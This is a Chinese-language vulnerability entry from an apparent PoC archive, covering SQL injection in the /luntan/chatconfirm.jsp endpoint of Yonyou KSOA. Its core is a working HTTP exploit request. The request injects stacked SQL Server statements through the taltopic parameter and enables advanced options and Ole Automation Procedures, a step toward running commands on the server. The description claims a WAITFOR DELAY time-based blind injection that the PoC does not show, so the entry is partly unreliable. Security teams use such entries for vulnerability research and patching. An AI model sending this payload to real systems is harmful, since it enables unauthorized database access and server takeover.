---
title: 用友-时空KSOA /luntan/chatconfirm.jsp SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 用友
product: 用友
published: '2026-01-23'
poc: Public
language: http
source: https://gobysec.net/updates#Yonyou-Kongshi
biupoc_url: https://poc.biu.life/ti/xN9Vrc09vAkuMr68m8L22WXUkGQH-fZeW__O6sLxnzQayXr0mBgMPalvMcrev1c8TKE0b68N11LAYp-1tAFsi2kMANGv48s1jjYiFlMHZYJv2aLwNQ
references:
- https://cn-sec.com/archives/4798171.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3fillKP.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/658151338
- https://www.cnblogs.com/pursue-security/p/17775843.html
- https://www.knowsafe.com/ti/info/0/1004847
- https://bbs.decoyit.com/thread-587-1-1.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA-linkadd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/135295845
- https://security.zone.ci/secarticles/wx/497701.html
- https://www.cnblogs.com/fengzun/articles/18335753
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA-imagefield%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/poc/DVB-2023-4909.html
---

# 用友-时空KSOA /luntan/chatconfirm.jsp SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xN9Vrc09vAkuMr68m8L22WXUkGQH-fZeW__O6sLxnzQayXr0mBgMPalvMcrev1c8TKE0b68N11LAYp-1tAFsi2kMANGv48s1jjYiFlMHZYJv2aLwNQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：用友
- **收录日期**：2026-01-23
- **PoC 状态**：Public

## 描述

用友-时空KSOA系统的/luntan/chatconfirm.jsp接口存在SQL时间盲注漏洞，攻击者可通过构造恶意taltopic参数注入SQL语句，利用WAITFOR DELAY实现时间延迟，获取数据库敏感信息，进一步可能导致系统被入侵控制。

## PoC

```http
GET /luntan/chatconfirm.jsp?taltopic=';EXEC%20sp%5Fconfigure%20%27show%20advanced%20options%27%2C%201%3BRECONFIGURE%20WITH%20OVERRIDE%3BEXEC%20sp%5Fconfigure%20%27Ole%20Automation%20Procedures%27%2C%201%3BRECONFIGURE%20WITH%20OVERRIDE-- HTTP/1.1
```

独立文件：[`pocs/2026/2026_用友-时空ksoa-luntan-chatconfirm-jsp-sql-注入漏洞.http`](../../pocs/2026/2026_用友-时空ksoa-luntan-chatconfirm-jsp-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Yonyou-Kongshi
- https://cn-sec.com/archives/4798171.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3fillKP.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/658151338
- https://www.cnblogs.com/pursue-security/p/17775843.html
- https://www.knowsafe.com/ti/info/0/1004847
- https://bbs.decoyit.com/thread-587-1-1.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA-linkadd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/135295845
- https://security.zone.ci/secarticles/wx/497701.html
- https://www.cnblogs.com/fengzun/articles/18335753
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA-imagefield%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/poc/DVB-2023-4909.html
